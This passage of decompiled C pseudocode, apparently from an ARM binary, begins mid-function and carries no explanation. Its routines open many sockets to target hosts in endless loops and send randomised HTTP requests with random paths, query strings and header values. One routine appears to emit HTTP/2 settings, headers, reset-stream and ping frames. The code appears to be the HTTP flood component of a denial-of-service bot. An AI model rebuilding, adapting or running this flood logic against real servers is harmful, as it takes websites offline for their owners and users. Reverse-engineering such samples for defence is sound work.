                    uVar7 = FUN_00033818();
                    iVar8 = uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_0000fd30 >> 0x22) * -6;
                    if (iVar8 + 5 < 1) {
                      iVar15 = 1;
                    }
                    else {
                      iVar10 = 1;
                      do {
                        uVar7 = FUN_00033818();
                        iVar15 = iVar10 + 1;
                        local_188[iVar10] =
                             *(undefined1 *)
                              (DAT_0000fd38 +
                              uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_0000fd34 >> 0x23) *
                                      -0x24);
                        if (iVar15 == iVar8 + 6) break;
                        iVar10 = iVar15;
                      } while (iVar15 != 0x7e);
                    }
                    uVar7 = FUN_00033818();
                    iVar8 = iVar15;
                    if ((uVar7 == (uint)((ulonglong)uVar7 * (ulonglong)DAT_0000fd30 >> 0x21) * 3) &&
                       (iVar15 < 0x76)) {
                      local_188[iVar15] = 0x3f;
                      local_188[iVar15 + 1] = 0x71;
                      local_188[iVar15 + 2] = 0x3d;
                      uVar7 = FUN_00033818();
                      iVar10 = (int)((ulonglong)uVar7 * (ulonglong)DAT_0000fd44);
                      iVar17 = uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_0000fd44 >> 0x22) *
                                       -5;
                      iVar8 = iVar15 + 3;
                      if (0 < iVar17 + 3) {
                        iVar16 = iVar15 + 3;
                        do {
                          uVar7 = FUN_00033818(uVar7,iVar10);
                          uVar7 = uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_0000fd34 >> 0x23)
                                          * -0x24;
                          iVar10 = iVar16 + 0x48;
                          iVar8 = iVar16 + 1;
                          local_188[iVar16] = *(undefined1 *)(DAT_0000fd38 + uVar7);
                          if (iVar8 == iVar15 + 6 + iVar17) break;
                          iVar16 = iVar8;
                        } while (iVar8 != 0x7f);
                      }
                    }
                    local_188[iVar8] = 0;
                  }
                  else {
                    FUN_00044878(local_188,0x80,DAT_0000fd40,pcVar2);
                  }
                  if ((pcVar3 == (char *)0x0) || (*pcVar3 == '\0')) {
                    iVar8 = FUN_000493cc(2,iVar18 + 0x10,auStack_88,0x40);
                    if (iVar8 == 0) {
                      FUN_00044878(auStack_88,0x40,DAT_0000fd48);
                    }
                  }
                  else {
                    FUN_00044878(auStack_88,0x40,DAT_0000fd40,pcVar3);
                  }
                  uVar7 = puVar14[2];
                  if ((pcVar4 == (char *)0x0) || (pcVar19 = pcVar4, *pcVar4 == '\0')) {
                    uVar11 = FUN_00033818();
                    pcVar19 = *(char **)(DAT_0000fd3c + (uVar11 & 7) * 4);
                  }
                  iVar8 = FUN_00024644(uVar7 + unaff_r9,0x780 - unaff_r9,param_5,local_188,
                                       auStack_88,pcVar19,local_194);
                  if (iVar8 < 1) break;
                  local_18c = local_18c + 1;
                  unaff_r9 = unaff_r9 + iVar8;
                } while (local_18c != 3);
                puVar14[3] = unaff_r9;
                puVar14[4] = 0;
                if ((int)unaff_r9 < 1) goto LAB_0000fbb4;
                uVar7 = puVar14[2];
              }
              uVar11 = puVar14[4];
              uVar12 = puVar14[3];
              if ((int)uVar11 < (int)uVar12) {
                while( true ) {
                  iVar18 = FUN_00049d30(*puVar14,uVar11 + uVar7,uVar12 - uVar11,0x4000);
                  if (iVar18 < 1) break;
                  uVar12 = puVar14[3];
                  uVar11 = iVar18 + puVar14[4];
                  puVar14[4] = uVar11;
                  if ((int)uVar12 <= (int)uVar11) {
                    uVar7 = puVar14[2];
                    goto LAB_0000f904;
                  }
                  uVar7 = puVar14[2];
                }
                if ((iVar18 == 0) ||
                   (piVar9 = (int *)FUN_00042ab8(), *piVar9 != 4 && *piVar9 != 0xb)) {
                  if (-1 < (int)*puVar14) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar14[2]);
                  local_190 = 0;
                  *puVar14 = 0xffffffff;
                  puVar14[1] = 0;
                  puVar14[2] = 0;
                  puVar14[3] = 0;
                  puVar14[4] = 0;
                }
                else {
LAB_0000f9d4:
                  local_190 = 0;
                }
              }
              else {
LAB_0000f904:
                FUN_0004b1e0(uVar7);
                local_190 = 0;
                puVar14[2] = 0;
                puVar14[3] = 0;
                puVar14[4] = 0;
              }
            }
          }
LAB_0000f77c:
          iVar6 = iVar6 + 1;
          puVar14 = puVar14 + 5;
        } while (iVar6 != iVar13);
        if (local_190 != 0) {
          FUN_0004c680(2000);
        }
        local_1a8 = local_1a8 + 1;
        if (0x95 < local_1a8) {
          iVar6 = 0;
          puVar14 = puVar5;
          do {
            iVar6 = iVar6 + 1;
            if (-1 < (int)*puVar14) {
              FUN_0004ce30();
            }
            FUN_0004b1e0(puVar14[2]);
            *puVar14 = 0xffffffff;
            puVar14[1] = 0;
            puVar14[2] = 0;
            puVar14[3] = 0;
            puVar14[4] = 0;
            puVar14 = puVar14 + 5;
          } while (iVar6 != iVar13);
          local_1a8 = 0;
        }
      } while( true );
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000fd4c @ 0000fd4c
// ---------------------------------------------------------

void FUN_0000fd4c(void)

{
  FUN_0000f580();
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000fd78 @ 0000fd78
// ---------------------------------------------------------

void FUN_0000fd78(void)

{
  FUN_0000f580();
  return;
}

// ---------------------------------------------------------
// Function: FUN_0000fda4 @ 0000fda4
// ---------------------------------------------------------

void FUN_0000fda4(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  uint uVar2;
  char *pcVar3;
  char *pcVar4;
  char *pcVar5;
  uint *puVar6;
  int iVar7;
  uint uVar8;
  int iVar9;
  int *piVar10;
  undefined4 uVar11;
  int extraout_r1;
  uint uVar12;
  uint uVar13;
  int iVar14;
  int iVar15;
  uint *puVar16;
  undefined1 *puVar17;
  int iVar18;
  uint unaff_r11;
  char *pcVar19;
  int local_1b0;
  int local_19c;
  uint local_198;
  uint local_190;
  undefined1 local_188 [116];
  undefined1 local_114 [11];
  undefined1 uStack_109;
  uint local_108 [32];
  undefined1 auStack_88 [64];
  undefined2 local_48;
  ushort uStack_46;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  uint local_2c [2];
  
  if (param_1 != 0) {
    uVar2 = FUN_0000b7d0(param_3,param_4,7,0x50);
    if (uVar2 * 0x10000 - 0x10000 < 0xfffd0001) {
      uVar2 = uVar2 & 0xffff;
    }
    else {
      uVar2 = 0x50;
    }
    pcVar3 = (char *)FUN_0000aea8(param_3,param_4,0x28,0);
    pcVar4 = (char *)FUN_0000aea8(param_3,param_4,0x29,0);
    pcVar5 = (char *)FUN_0000aea8(param_3,param_4,0x2b,0);
    local_19c = FUN_0000b7d0(param_3,param_4,0,0x60);
    if (local_19c < 0) {
      local_19c = 0;
    }
    else if (0xbf < local_19c) {
      local_19c = 0xc0;
    }
    iVar14 = param_1;
    if (param_1 < 0xa0) {
      iVar14 = 0xa0;
    }
    puVar6 = (uint *)FUN_0004aa7c(iVar14,0x14);
    if (puVar6 != (uint *)0x0) {
      puVar6[4] = 0;
      puVar6[1] = 0;
      puVar6[2] = 0;
      puVar6[3] = 0;
      *puVar6 = 0xffffffff;
      iVar7 = 1;
      puVar16 = puVar6;
      do {
        iVar7 = iVar7 + 1;
        puVar16[5] = 0xffffffff;
        puVar16[6] = 0;
        puVar16[7] = 0;
        puVar16[8] = 0;
        puVar16[9] = 0;
        puVar16 = puVar16 + 5;
      } while (iVar7 != iVar14);
      local_1b0 = 0;
      do {
        local_198 = 1;
        iVar7 = 0;
        puVar16 = puVar6;
        do {
          FUN_0003e4c4(iVar7,param_1);
          uVar8 = *puVar16;
          iVar15 = extraout_r1 * 0x18 + param_2;
          if ((int)uVar8 < 0) {
            local_44 = *(undefined4 *)(iVar15 + 0x10);
            _local_48 = CONCAT22((ushort)(uVar2 >> 8) | (ushort)((uVar2 & 0xff) << 8),2);
            local_30 = 1;
            local_40 = 0;
            local_3c = 0;
            uVar8 = FUN_00049ebc(2,1,0);
            if (uVar8 == 0xffffffff) {
              *puVar16 = 0xffffffff;
            }
            else {
              FUN_00041168(uVar8,4,0x800);
              FUN_00049e74(uVar8,6,1,&local_30,4);
              iVar15 = FUN_00049970(uVar8,&local_48,0x10);
              if ((iVar15 == -1) && (piVar10 = (int *)FUN_00042ab8(), *piVar10 != 0x73)) {
                FUN_0004ce30(uVar8);
                *puVar16 = 0xffffffff;
              }
              else {
                *puVar16 = uVar8;
                if (-1 < (int)uVar8) goto LAB_000101ec;
              }
            }
          }
          else {
            uVar12 = puVar16[1];
            if (uVar12 == 0) {
              local_108[0] = uVar12;
              local_2c[0] = uVar12;
              local_30 = 4;
              iVar9 = 4;
              do {
                iVar18 = iVar9;
                *(undefined4 *)(iVar18 + (int)local_108) = 0;
                iVar9 = iVar18 + 4;
              } while (iVar18 + 4 != 0x80);
              local_108[uVar8 >> 5] = local_108[uVar8 >> 5] | iVar18 + -0x7b << (uVar8 & 0x1f);
              local_38 = 0;
              local_34 = 0;
              iVar9 = FUN_00041df0(uVar8 + iVar18 + -0x7b,0,local_108,0,&local_38);
              if (iVar9 != 1) goto LAB_0000ffd0;
              FUN_00049a28(*puVar16,1,4,local_2c,&local_30);
              if (local_2c[0] == 0) {
                puVar16[1] = 1;
                local_198 = local_2c[0];
                goto LAB_00010088;
              }
LAB_000103a0:
              if (-1 < (int)*puVar16) {
                FUN_0004ce30();
              }
              FUN_0004b1e0(puVar16[2]);
              *puVar16 = 0xffffffff;
              puVar16[4] = 0;
              puVar16[1] = 0;
              puVar16[2] = 0;
              puVar16[3] = 0;
            }
            else {
LAB_00010088:
              uVar8 = puVar16[2];
              if (uVar8 == 0) {
                uVar8 = FUN_0004a144(0xa00);
                if (uVar8 != 0) {
                  unaff_r11 = 0;
                }
                puVar16[2] = uVar8;
                local_190 = unaff_r11;
                if (uVar8 == 0) {
                  if (-1 < (int)*puVar16) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar16[2]);
                  *puVar16 = 0xffffffff;
                  puVar16[4] = 0;
                  puVar16[1] = 0;
                  puVar16[2] = 0;
                  puVar16[3] = 0;
                  goto LAB_0000ffd0;
                }
                do {
                  uVar8 = FUN_00033818();
                  if ((pcVar3 == (char *)0x0) || (*pcVar3 == '\0')) {
                    local_188[0] = 0x2f;
                    uVar12 = FUN_00033818();
                    iVar9 = uVar12 + (uint)((ulonglong)uVar12 * (ulonglong)DAT_000105d8 >> 0x22) *
                                     -6;
                    if (0 < iVar9 + 6) {
                      uVar12 = 1;
                      do {
                        uVar13 = FUN_00033818();
                        local_188[uVar12] =
                             *(undefined1 *)
                              (DAT_000105e4 +
                              uVar13 + (uint)((ulonglong)uVar13 * (ulonglong)DAT_000105e0 >> 0x23) *
                                       -0x24);
                        uVar12 = uVar12 + 1;
                        if (uVar12 == iVar9 + 7U) goto LAB_0001044c;
                      } while (uVar12 != 0x74);
                      puVar17 = local_114;
                      local_114[0] = 0;
                      goto LAB_000102a4;
                    }
LAB_00010294:
                    local_188[1] = 0;
                    puVar17 = local_188 + 1;
                    uVar12 = 1;
                    uVar13 = FUN_00033818();
                    if ((uVar13 & 3) == 0) {
                      puVar17 = local_188 + 1;
                    }
                    else {
LAB_00010470:
                      iVar9 = FUN_00047df0(local_188,0x3f);
                      if (iVar9 == 0) {
                        uVar1 = 0x3f;
                      }
                      else {
                        uVar1 = 0x26;
                      }
                      *puVar17 = uVar1;
                      local_188[uVar12 + 1] = 0x62;
                      iVar9 = uVar12 + 3;
                      local_188[uVar12 + 2] = 0x3d;
                      uVar13 = FUN_00033818();
                      iVar18 = uVar13 + (uint)((ulonglong)uVar13 * (ulonglong)DAT_000105e8 >> 0x22)
                                        * -5;
                      if ((iVar18 + 4 < 1) || (0x7e < iVar9)) {
LAB_00010524:
                        puVar17 = local_188 + iVar9;
                      }
                      else {
                        do {
                          uVar13 = FUN_00033818();
                          local_188[iVar9] =
                               *(undefined1 *)
                                (DAT_000105e4 +
                                uVar13 + (uint)((ulonglong)uVar13 * (ulonglong)DAT_000105e0 >> 0x23)
                                         * -0x24);
                          iVar9 = iVar9 + 1;
                          if (iVar9 == uVar12 + 7 + iVar18) goto LAB_00010524;
                        } while (iVar9 != 0x7f);
                        puVar17 = &uStack_109;
                      }
                    }
                  }
                  else {
                    uVar12 = FUN_00044878(local_188,0x80,DAT_000105cc,pcVar3);
                    if (0x7f < uVar12) {
                      local_188[0] = 0x2f;
                      goto LAB_00010294;
                    }
LAB_0001044c:
                    local_188[uVar12] = 0;
                    puVar17 = local_188 + uVar12;
                    if ((int)uVar12 < 0x74) {
                      uVar13 = FUN_00033818();
                      puVar17 = local_188 + uVar12;
                      if ((uVar13 & 3) == 0) goto LAB_000102a4;
                      goto LAB_00010470;
                    }
                  }
LAB_000102a4:
                  *puVar17 = 0;
                  if ((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) {
                    uVar11 = FUN_000497ec(*(undefined4 *)(iVar15 + 0x10));
                    FUN_00044878(auStack_88,0x40,DAT_000105cc,uVar11);
                  }
                  else {
                    FUN_00044878(auStack_88,0x40,DAT_000105cc,pcVar4);
                  }
                  uVar11 = DAT_000105d0;
                  if ((uVar8 & 1) != 0) {
                    uVar11 = DAT_000105d4;
                  }
                  uVar12 = puVar16[2];
                  if ((pcVar5 == (char *)0x0) || (pcVar19 = pcVar5, *pcVar5 == '\0')) {
                    uVar13 = FUN_00033818();
                    pcVar19 = *(char **)(DAT_000105dc +
                                        (uVar13 + (uint)((ulonglong)uVar13 * (ulonglong)DAT_000105d8
                                                        >> 0x22) * -6) * 4);
                  }
                  iVar9 = local_19c;
                  if ((uVar8 & 1) == 0) {
                    iVar9 = 0;
                  }
                  iVar9 = FUN_00024644(uVar12 + unaff_r11,0xa00 - unaff_r11,uVar11,local_188,
                                       auStack_88,pcVar19,iVar9);
                  if (iVar9 < 1) break;
                  local_190 = local_190 + 1;
                  unaff_r11 = unaff_r11 + iVar9;
                } while (local_190 != 4);
                puVar16[3] = unaff_r11;
                puVar16[4] = 0;
                if ((int)unaff_r11 < 1) goto LAB_000103a0;
                uVar8 = puVar16[2];
              }
              uVar12 = puVar16[4];
              uVar13 = puVar16[3];
              if ((int)uVar12 < (int)uVar13) {
                while( true ) {
                  iVar15 = FUN_00049d30(*puVar16,uVar12 + uVar8,uVar13 - uVar12,0x4000);
                  if (iVar15 < 1) break;
                  uVar13 = puVar16[3];
                  uVar12 = iVar15 + puVar16[4];
                  puVar16[4] = uVar12;
                  if ((int)uVar13 <= (int)uVar12) {
                    uVar8 = puVar16[2];
                    goto LAB_0001011c;
                  }
                  uVar8 = puVar16[2];
                }
                if ((iVar15 == 0) ||
                   (piVar10 = (int *)FUN_00042ab8(), *piVar10 != 4 && *piVar10 != 0xb)) {
                  if (-1 < (int)*puVar16) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar16[2]);
                  local_198 = 0;
                  *puVar16 = 0xffffffff;
                  puVar16[1] = 0;
                  puVar16[2] = 0;
                  puVar16[3] = 0;
                  puVar16[4] = 0;
                }
                else {
LAB_000101ec:
                  local_198 = 0;
                }
              }
              else {
LAB_0001011c:
                FUN_0004b1e0(uVar8);
                local_198 = 0;
                puVar16[2] = 0;
                puVar16[3] = 0;
                puVar16[4] = 0;
              }
            }
          }
LAB_0000ffd0:
          iVar7 = iVar7 + 1;
          puVar16 = puVar16 + 5;
        } while (iVar7 != iVar14);
        if (local_198 != 0) {
          FUN_0004c680(2000);
        }
        local_1b0 = local_1b0 + 1;
        if (0x95 < local_1b0) {
          iVar7 = 0;
          puVar16 = puVar6;
          do {
            iVar7 = iVar7 + 1;
            if (-1 < (int)*puVar16) {
              FUN_0004ce30();
            }
            FUN_0004b1e0(puVar16[2]);
            *puVar16 = 0xffffffff;
            puVar16[1] = 0;
            puVar16[2] = 0;
            puVar16[3] = 0;
            puVar16[4] = 0;
            puVar16 = puVar16 + 5;
          } while (iVar7 != iVar14);
          local_1b0 = 0;
        }
      } while( true );
    }
  }
  return;
}

// ---------------------------------------------------------
// Function: FUN_000105ec @ 000105ec
// ---------------------------------------------------------

void FUN_000105ec(int param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  uint uVar2;
  char *pcVar3;
  char *pcVar4;
  char *pcVar5;
  uint *puVar6;
  uint uVar7;
  int iVar8;
  int *piVar9;
  int iVar10;
  int extraout_r1;
  undefined4 uVar11;
  int iVar12;
  uint uVar13;
  uint uVar14;
  uint *puVar15;
  int iVar16;
  int iVar17;
  undefined1 *puVar18;
  int iVar19;
  char *pcVar20;
  ulonglong uVar21;
  int local_3b4;
  int local_3a0;
  int local_39c;
  undefined1 auStack_394 [512];
  uint local_194 [32];
  undefined1 local_114 [84];
  undefined1 local_c0 [11];
  undefined1 uStack_b5;
  undefined1 auStack_b4 [64];
  undefined1 local_74;
  undefined1 local_73;
  undefined1 local_72;
  undefined1 local_71;
  undefined1 local_70;
  undefined1 local_6f;
  undefined1 local_6e;
  undefined1 local_6d;
  undefined1 local_6c;
  undefined1 local_6b;
  undefined1 local_6a;
  undefined1 local_69;
  undefined1 local_68;
  undefined1 local_67;
  undefined1 local_66;
  undefined1 local_65;
  undefined1 local_64;
  undefined1 local_63;
  undefined1 local_62;
  undefined1 local_61;
  undefined1 local_60;
  undefined1 local_5f;
  undefined1 local_5e;
  undefined1 local_5d;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined1 local_4c;
  undefined1 local_4b;
  undefined1 local_4a;
  undefined1 local_49;
  undefined1 local_48;
  undefined1 local_47;
  undefined1 local_46;
  undefined1 local_45;
  undefined4 local_44;
  undefined4 local_40;
  byte local_39;
  undefined1 local_38;
  undefined1 local_37;
  undefined1 local_36;
  char local_35;
  undefined1 local_34;
  undefined1 local_33;
  undefined1 local_32;
  undefined1 local_31;
  undefined4 local_30;
  uint local_2c [2];
  
  if (param_1 != 0) {
    uVar2 = FUN_0000b7d0(param_3,param_4,7,0x50);
    if (uVar2 * 0x10000 - 0x10000 < 0xfffd0001) {
      uVar2 = uVar2 & 0xffff;
    }
    else {
      uVar2 = 0x50;
    }
    pcVar3 = (char *)FUN_0000aea8(param_3,param_4,0x28,0);
    pcVar4 = (char *)FUN_0000aea8(param_3,param_4,0x29,0);
    iVar12 = param_1;
    if (param_1 < 0x60) {
      iVar12 = 0x60;
    }
    pcVar5 = (char *)FUN_0000aea8(param_3,param_4,0x2b,0);
    puVar6 = (uint *)FUN_0004aa7c(iVar12,0x18);
    if (puVar6 != (uint *)0x0) {
      iVar10 = 1;
      *puVar6 = 0xffffffff;
      puVar6[4] = 0;
      puVar6[1] = 0;
      puVar6[2] = 0;
      puVar6[3] = 0;
      puVar6[5] = 1;
      puVar15 = puVar6;
      do {
        iVar10 = iVar10 + 1;
        puVar15[6] = 0xffffffff;
        puVar15[0xb] = 1;
        puVar15[7] = 0;
        puVar15[8] = 0;
        puVar15[9] = 0;
        puVar15[10] = 0;
        puVar15 = puVar15 + 6;
      } while (iVar10 != iVar12);
      local_3b4 = 0;
      do {
        iVar10 = 0;
        puVar15 = puVar6;
        do {
          FUN_0003e4c4(iVar10,param_1);
          uVar7 = *puVar15;
          iVar19 = extraout_r1 * 0x18 + param_2;
          if ((int)uVar7 < 0) {
            local_58 = *(undefined4 *)(iVar19 + 0x10);
            local_5c = CONCAT22((ushort)(uVar2 >> 8) | (ushort)((uVar2 & 0xff) << 8),2);
            local_30 = 1;
            local_54 = 0;
            local_50 = 0;
            uVar7 = FUN_00049ebc(2,1,0);
            if (uVar7 == 0xffffffff) {
              *puVar15 = 0xffffffff;
            }
            else {
              FUN_00041168(uVar7,4,0x800);
              FUN_00049e74(uVar7,6,1,&local_30,4);
              iVar19 = FUN_00049970(uVar7,&local_5c,0x10);
              if ((iVar19 == -1) && (piVar9 = (int *)FUN_00042ab8(), *piVar9 != 0x73)) {
                FUN_0004ce30(uVar7);
                *puVar15 = 0xffffffff;
              }
              else {
                *puVar15 = uVar7;
                if (-1 < (int)uVar7) {
                  puVar15[1] = 0;
                  uVar7 = FUN_0004a144(0x800);
                  puVar15[2] = uVar7;
                  if (uVar7 == 0) {
                    uVar7 = *puVar15;
                    goto joined_r0x00011014;
                  }
                  puVar15[5] = 1;
                  thunk_FUN_0003cfdc(uVar7,DAT_000110d0,0x18);
                  local_73 = 2;
                  local_69 = 0xe8;
                  local_65 = 0x10;
                  local_61 = 5;
                  local_6a = 3;
                  local_5e = 0x40;
                  local_74 = 0;
                  local_72 = 0;
                  local_71 = 0;
                  local_70 = 0;
                  local_6f = 0;
                  local_6e = 0;
                  local_6d = 3;
                  local_6c = 0;
                  local_6b = 0;
                  local_68 = 0;
                  local_67 = 4;
                  local_66 = 0;
                  local_64 = 0;
                  local_63 = 0;
                  local_62 = 0;
                  local_60 = 0;
                  local_5f = 0;
                  local_5d = 0;
                  uVar7 = FUN_000241c4(uVar7,0x800,0x18,4,0,0,&local_74,0x18);
                  puVar15[4] = 0;
                  puVar15[3] = uVar7;
                }
              }
            }
          }
          else {
            uVar13 = puVar15[1];
            if (uVar13 == 0) {
              local_194[0] = uVar13;
              local_2c[0] = uVar13;
              local_30 = 4;
              iVar8 = 4;
              do {
                iVar16 = iVar8;
                *(undefined4 *)(iVar16 + (int)local_194) = 0;
                iVar8 = iVar16 + 4;
              } while (iVar16 + 4 != 0x80);
              local_194[uVar7 >> 5] = local_194[uVar7 >> 5] | iVar16 + -0x7b << (uVar7 & 0x1f);
              local_44 = 0;
              local_40 = 0;
              iVar8 = FUN_00041df0(uVar7 + iVar16 + -0x7b,0,local_194,0,&local_44);
              if (iVar8 == 1) {
                FUN_00049a28(*puVar15,1,4,local_2c,&local_30);
                if (local_2c[0] == 0) {
                  puVar15[1] = 1;
                  goto LAB_00010860;
                }
                if (-1 < (int)*puVar15) {
                  FUN_0004ce30();
                }
                FUN_0004b1e0(puVar15[2]);
                *puVar15 = 0xffffffff;
                puVar15[4] = 0;
                puVar15[5] = 1;
                puVar15[1] = 0;
                puVar15[2] = 0;
                puVar15[3] = 0;
              }
            }
            else {
LAB_00010860:
              uVar7 = puVar15[2];
              if (uVar7 == 0) {
                uVar7 = FUN_0004a144(0x800);
                puVar15[2] = uVar7;
                if (uVar7 == 0) {
                  uVar7 = *puVar15;
joined_r0x00011014:
                  if (-1 < (int)uVar7) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar15[2]);
                  *puVar15 = 0xffffffff;
                  puVar15[4] = 0;
                  puVar15[5] = 1;
                  puVar15[1] = 0;
                  puVar15[2] = 0;
                  puVar15[3] = 0;
                }
                else {
                  local_39c = 0;
                  local_3a0 = 0;
                  do {
                    if ((pcVar3 == (char *)0x0) || (*pcVar3 == '\0')) {
                      local_114[0] = 0x2f;
                      uVar7 = FUN_00033818();
                      iVar8 = uVar7 + (uint)((ulonglong)uVar7 * (ulonglong)DAT_000110ec >> 0x22) *
                                      -6;
                      if (iVar8 + 6 < 1) {
                        uVar7 = 1;
                        puVar18 = local_114 + 1;
                        local_114[1] = 0;
                        goto LAB_00010ba8;
                      }
                      uVar13 = 1;
                      do {
                        uVar14 = FUN_00033818();
                        uVar7 = uVar13 + 1;
                        local_114[uVar13] =
                             *(undefined1 *)
                              (DAT_000110e0 +
                              uVar14 + (uint)((ulonglong)uVar14 * (ulonglong)DAT_000110dc >> 0x23) *
                                       -0x24);
                        if (uVar7 == iVar8 + 7U) goto LAB_00010fbc;
                        uVar13 = uVar7;
                      } while (uVar7 != 0x54);
                      puVar18 = local_c0;
                      local_c0[0] = 0;
                    }
                    else {
                      uVar7 = FUN_00044878(local_114,0x60,DAT_000110d4,pcVar3);
                      if (uVar7 < 0x60) {
LAB_00010fbc:
                        local_114[uVar7] = 0;
                        puVar18 = local_114 + uVar7;
                        if (0x53 < (int)uVar7) goto LAB_00010c80;
                      }
                      else {
                        local_114[0] = 0x2f;
                        local_114[1] = 0;
                        uVar7 = 1;
                        puVar18 = local_114 + 1;
                      }
LAB_00010ba8:
                      iVar8 = FUN_00047df0(local_114,0x3f);
                      if (iVar8 == 0) {
                        uVar1 = 0x3f;
                      }
                      else {
                        uVar1 = 0x26;
                      }
                      *puVar18 = uVar1;
                      local_114[uVar7 + 1] = 0x62;
                      local_114[uVar7 + 2] = 0x3d;
                      uVar13 = FUN_00033818();
                      uVar11 = (undefined4)((ulonglong)uVar13 * (ulonglong)DAT_000110d8);
                      iVar8 = uVar13 + (uint)((ulonglong)uVar13 * (ulonglong)DAT_000110d8 >> 0x22) *
                                       -5;
                      if (iVar8 + 4 < 1) {
                        puVar18 = local_114 + uVar7 + 3;
                      }
                      else if ((int)(uVar7 + 3) < 0x5f) {
                        iVar16 = uVar7 + 3;
                        do {
                          uVar21 = FUN_00033818(uVar13,uVar11);
                          uVar11 = (undefined4)(uVar21 >> 0x20);
                          uVar13 = iVar16 + 0x2c4;
                          iVar17 = iVar16 + 1;
                          local_114[iVar16] =
                               *(undefined1 *)
                                (DAT_000110e0 +
                                (int)uVar21 +
                                (uint)((uVar21 & 0xffffffff) * (ulonglong)DAT_000110dc >> 0x23) *
                                -0x24);
                          if (iVar17 == uVar7 + 7 + iVar8) {
                            puVar18 = local_114 + iVar16 + 1;
                            goto LAB_00010c80;
                          }
                          iVar16 = iVar17;
                        } while (iVar17 != 0x5f);
                        puVar18 = &uStack_b5;
                      }
                      else {
                        puVar18 = local_114 + uVar7 + 3;
                      }
                    }
LAB_00010c80:
                    *puVar18 = 0;
                    if ((pcVar4 == (char *)0x0) || (*pcVar4 == '\0')) {
                      uVar11 = FUN_000497ec(*(undefined4 *)(iVar19 + 0x10));
                      FUN_00044878(auStack_b4,0x40,DAT_000110d4,uVar11);
                    }
                    else {
                      FUN_00044878(auStack_b4,0x40,DAT_000110d4,pcVar4);
                    }
                    uVar7 = FUN_00033818();
                    if ((pcVar5 == (char *)0x0) || (pcVar20 = pcVar5, *pcVar5 == '\0')) {
                      uVar13 = FUN_00033818();
                      pcVar20 = *(char **)(DAT_000110e4 + (uVar13 & 3) * 4);
                    }
                    iVar8 = FUN_00024eb4(auStack_394,0x200,(uVar7 & 3) == 0,local_114,auStack_b4,
                                         pcVar20);
                    if (0 < iVar8) {
                      if (local_3a0 == 2) {
                        uVar11 = 5;
                      }
                      else {
                        uVar11 = 4;
                      }
                      iVar8 = FUN_000241c4(puVar15[2],0x800,local_39c,1,uVar11,puVar15[5],
                                           auStack_394,iVar8);
                      if (local_39c != iVar8) {
                        uVar13 = puVar15[5];
                        local_39 = (byte)(uVar13 >> 0x18) & 0x7f;
                        uVar14 = puVar15[2];
                        local_38 = (undefined1)(uVar13 >> 0x10);
                        local_37 = (undefined1)(uVar13 >> 8);
                        local_36 = (undefined1)uVar13;
                        uVar7 = FUN_00033818();
                        local_35 = (char)uVar7 +
                                   (char)(uint)((ulonglong)uVar7 * (ulonglong)DAT_000110e8 >> 0x27)
                                   * '\x10' + '\x10';
                        local_39c = FUN_000241c4(uVar14,0x800,iVar8,2,0,uVar13,&local_39,5);
                        puVar15[5] = puVar15[5] + 2;
                      }
                    }
                    local_3a0 = local_3a0 + 1;
                  } while (local_3a0 != 3);
                  uVar7 = puVar15[2];
                  local_4c = FUN_00033818();
                  local_4b = FUN_00033818();
                  local_4a = FUN_00033818();
                  local_49 = FUN_00033818();
                  local_48 = FUN_00033818();
                  local_47 = FUN_00033818();
                  local_46 = FUN_00033818();
                  local_45 = FUN_00033818();
                  uVar11 = FUN_000241c4(uVar7,0x800,local_39c,6,0,0,&local_4c,8);
                  uVar13 = puVar15[2];
                  uVar7 = FUN_00033818();
                  iVar19 = (uVar7 & 0xfffff) + 1;
                  local_34 = 0;
                  local_31 = (undefined1)iVar19;
                  local_33 = (undefined1)((uint)iVar19 >> 0x10);
                  local_32 = (undefined1)((uint)iVar19 >> 8);
                  uVar7 = FUN_000241c4(uVar13,0x800,uVar11,8,0,0,&local_34,4);
                  if (3 < puVar15[5]) {
                    local_31 = 8;
                    local_34 = 0;
                    local_33 = 0;
                    local_32 = 0;
                    uVar7 = FUN_000241c4(puVar15[2],0x800,uVar7,3,0,puVar15[5] - 4,&local_34,4);
                  }
                  puVar15[3] = uVar7;
                  puVar15[4] = 0;
                  if (0 < (int)uVar7) {
                    uVar7 = puVar15[2];
                    goto LAB_0001086c;
                  }
                  if (-1 < (int)*puVar15) {
                    FUN_0004ce30();
                  }
                  FUN_0004b1e0(puVar15[2]);
                  *puVar15 = 0xffffffff;
                  puVar15[4] = 0;
                  puVar15[5] = 1;
                  puVar15[1] = 0;
                  puVar15[2] = 0;
                  puVar15[3] = 0;
                }
              }
              else {
LAB_0001086c:
                uVar13 = puVar15[4];
                uVar14 = puVar15[3];
                if ((int)uVar13 < (int)uVar14) {
                  while( true ) {
                    iVar19 = FUN_00049d30(*puVar15,uVar13 + uVar7,uVar14 - uVar13,0x4000);
                    if (iVar19 < 1) break;
                    uVar14 = puVar15[3];
                    uVar13 = iVar19 + puVar15[4];
                    puVar15[4] = uVar13;
                    if ((int)uVar14 <= (int)uVar13) {
                      uVar7 = puVar15[2];
                      goto LAB_000108fc;
                    }
                    uVar7 = puVar15[2];
                  }
                  if ((iVar19 == 0) ||
                     (piVar9 = (int *)FUN_00042ab8(), *piVar9 != 4 && *piVar9 != 0xb)) {
                    if (-1 < (int)*puVar15) {
                      FUN_0004ce30();
                    }
                    FUN_0004b1e0(puVar15[2]);
                    *puVar15 = 0xffffffff;
                    puVar15[4] = 0;
                    puVar15[5] = 1;
                    puVar15[1] = 0;
                    puVar15[2] = 0;
                    puVar15[3] = 0;
                  }
                }
                else {
LAB_000108fc:
                  FUN_0004b1e0(uVar7);
                  puVar15[4] = 0;
